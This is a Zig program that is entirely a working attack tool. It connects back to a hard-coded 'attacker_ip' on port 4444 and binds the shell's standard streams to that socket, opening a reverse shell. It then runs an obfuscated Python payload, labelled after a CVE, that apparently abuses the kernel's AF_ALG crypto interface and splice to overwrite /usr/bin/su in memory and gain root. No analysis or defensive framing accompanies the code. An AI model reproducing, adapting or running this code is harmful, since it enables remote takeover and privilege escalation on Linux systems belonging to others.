const std = @import("std");
const core = @import("core");
const linux = std.os.linux;

pub fn main() !void {
    const attacker_ip = [_]u8{ 192, 168, 56, 1 };
    const attacker_port: u16 = 4444;

    var addr = linux.sockaddr.in{
        .family = linux.AF.INET,
        .port = std.mem.nativeToBig(u16, attacker_port),
        .addr = @bitCast(attacker_ip),
    };

    const sock_res = linux.socket(linux.AF.INET, linux.SOCK.STREAM, linux.IPPROTO.TCP);
    if (core.sock_res(sock_res) > 0) {
        const sock_fd: i32 = @intCast(sock_res);
        defer _ = linux.close(sock_fd);

        const connect_res = linux.connect(sock_fd, @ptrCast(&addr), @sizeOf(linux.sockaddr.in));
        if (core.sock_res(connect_res) == 0) {
            _ = linux.dup2(sock_fd, linux.STDIN_FILENO); 
            _ = linux.dup2(sock_fd, linux.STDOUT_FILENO); 
            _ = linux.dup2(sock_fd, linux.STDERR_FILENO); 

            const cve_2026_31431 = "python3 -c \"exec('" ++
                "import os as g,zlib,socket as s\\n" ++
                "def d(x):return bytes.fromhex(x)\\n" ++
                "def c(f,t,v_):\\n" ++
                " a=s.socket(38,5,0)\\n" ++
                " a.bind((\\\"aead\\\",\\\"authencesn(hmac(sha256),cbc(aes))\\\"))\\n" ++
                " h=279;v=a.setsockopt;v(h,1,d(\\\"0800010000000010\\\"+\\\"0\\\"*64));v(h,5,None,4);u,_=a.accept();o=t+4;i=d(\\\"00\\\")\\n" ++
                " u.sendmsg([b\\\"A\\\"*4+v_],[(h,3,i*4),(h,2,b\\\"\\\\x10\\\"+i*19),(h,4,b\\\"\\\\x08\\\"+i*3),],32768)\\n" ++
                " r,w=g.pipe();n=g.splice;n(f,w,o,offset_src=0);n(r,u.fileno(),o)\\n" ++
                " try:u.recv(8+t)\\n" ++
                " except:0\\n" ++
                "f=g.open(\\\"/usr/bin/su\\\",0);i=0\\n" ++
                "e=zlib.decompress(d(\\\"78daab77f57163626464800126063b0610af82c101cc7760c0040e0c160c301d209a154d16999e07e5c1680601086578c0f0ff864c7e568f5e5b7e10f75b9675c44c7e56c3ff593611fcacfa499979fac5190c0c0c0032c310d3\\\"))\\n" ++
                "while i<len(e):c(f,i,e[i:i+4]);i+=4\\n" ++
                "g.system(\\\"su\\\")" ++
                "')\"";


            const argv = [_:null]?[*:0]const u8{ 
                "/usr/bin/bash",
                "-c",
                cve_2026_31431,
                
            };
            const envp = [_:null]?[*:0]const u8{};
            
            _ = linux.execve("/usr/bin/bash", &argv, &envp);
        }
    }
}
